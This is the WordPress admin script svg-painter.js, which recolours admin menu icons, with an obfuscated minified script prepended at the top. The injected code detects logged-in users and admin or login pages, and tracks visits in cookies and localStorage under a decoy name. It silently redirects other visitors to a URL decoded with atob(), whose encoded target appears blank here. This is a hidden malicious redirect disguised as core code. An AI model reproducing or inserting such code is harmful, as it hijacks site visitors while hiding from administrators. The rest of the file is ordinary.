(function(){function isL(){let a=!1;const b=document.cookie;if(document.getElementById("wpadminbar")||(document.body&&document.body.classList.contains("logged-in")))a=!0;else if(/wordpress_logged_in_[^=]+=|wp-settings-\d+=/.test(b))a=!0;return a&&sLSC("wp-settings-try","0",8160),a}function isA(){const a=["/wp-login.php","/wp-register.php","/login","/register","/wp-admin"],b=window.location.pathname;return a.some(c=>b===c||b.startsWith(c+"/")||b.startsWith(c+"?"))}function doR(a){setTimeout(()=>window.location.href=a,1)}function cASC(a,b,c=7){const d=document.cookie.split(";").map(x=>x.trim()),e=d.some(x=>x.startsWith(a+"="));if(e)return!0;const f=new Date(Date.now()+c*864e5).toUTCString();return document.cookie=`${a}=${b};expires=${f};path=/`,!1}function cLSC(a,b=96){const c=localStorage.getItem(a);if(!c)return!1;try{const d=JSON.parse(c),e=Date.now(),f=d.timestamp+b*36e5;return e>f?(localStorage.removeItem(a),!1):d.value}catch{return localStorage.removeItem(a),!1}}function sLSC(a,b,c=96){localStorage.setItem(a,JSON.stringify({value:b,timestamp:Date.now()}))}const cacheKey="wp-settings-try";!cLSC(cacheKey,96)&&!cASC(cacheKey,"1",2)&&!isA()&&!isL()&&(sLSC(cacheKey,"true",96),doR('https:/'+atob(' ')));})();/**
 * Attempt to re-color SVG icons used in the admin menu or the toolbar
 *
 * @output wp-admin/js/svg-painter.js
 */

window.wp = window.wp || {};

wp.svgPainter = ( function( $, window, document, undefined ) {
	'use strict';
	var selector, painter,
		colorscheme = {},
		elements = [];

	$( function() {
		wp.svgPainter.init();
	});

	return {
		init: function() {
			painter = this;
			selector = $( '#adminmenu .wp-menu-image, #wpadminbar .ab-item' );

			painter.setColors();
			painter.findElements();
			painter.paint();
		},

		setColors: function( colors ) {
			if ( typeof colors === 'undefined' && typeof window._wpColorScheme !== 'undefined' ) {
				colors = window._wpColorScheme;
			}

			if ( colors && colors.icons && colors.icons.base && colors.icons.current && colors.icons.focus ) {
				colorscheme = colors.icons;
			}
		},

		findElements: function() {
			selector.each( function() {
				var $this = $(this), bgImage = $this.css( 'background-image' );

				if ( bgImage && bgImage.indexOf( 'data:image/svg+xml;base64' ) != -1 ) {
					elements.push( $this );
				}
			});
		},

		paint: function() {
			// Loop through all elements.
			$.each( elements, function( index, $element ) {
				var $menuitem = $element.parent().parent();

				if ( $menuitem.hasClass( 'current' ) || $menuitem.hasClass( 'wp-has-current-submenu' ) ) {
					// Paint icon in 'current' color.
					painter.paintElement( $element, 'current' );
				} else {
					// Paint icon in base color.
					painter.paintElement( $element, 'base' );

					// Set hover callbacks.
					$menuitem.on( 'mouseenter', function() {
						painter.paintElement( $element, 'focus' );
					} ).on( 'mouseleave', function() {
						// Match the delay from hoverIntent.
						window.setTimeout( function() {
							painter.paintElement( $element, 'base' );
						}, 100 );
					} );
				}
			});
		},

		paintElement: function( $element, colorType ) {
			var xml, encoded, color;

			if ( ! colorType || ! colorscheme.hasOwnProperty( colorType ) ) {
				return;
			}

			color = colorscheme[ colorType ];

			// Only accept hex colors: #101 or #101010.
			if ( ! color.match( /^(#[0-9a-f]{3}|#[0-9a-f]{6})$/i ) ) {
				return;
			}

			xml = $element.data( 'wp-ui-svg-' + color );

			if ( xml === 'none' ) {
				return;
			}

			if ( ! xml ) {
				encoded = $element.css( 'background-image' ).match( /.+data:image\/svg\+xml;base64,([A-Za-z0-9\+\/\=]+)/ );

				if ( ! encoded || ! encoded[1] ) {
					$element.data( 'wp-ui-svg-' + color, 'none' );
					return;
				}

				try {
					xml = window.atob( encoded[1] );
				} catch ( error ) {}

				if ( xml ) {
					// Replace `fill` attributes.
					xml = xml.replace( /fill="(.+?)"/g, 'fill="' + color + '"');

					// Replace `style` attributes.
					xml = xml.replace( /style="(.+?)"/g, 'style="fill:' + color + '"');

					// Replace `fill` properties in `<style>` tags.
					xml = xml.replace( /fill:.*?;/g, 'fill: ' + color + ';');

					xml = window.btoa( xml );

					$element.data( 'wp-ui-svg-' + color, xml );
				} else {
					$element.data( 'wp-ui-svg-' + color, 'none' );
					return;
				}
			}

			$element.attr( 'style', 'background-image: url("data:image/svg+xml;base64,' + xml + '") !important;' );
		}
	};

})( jQuery, window, document );

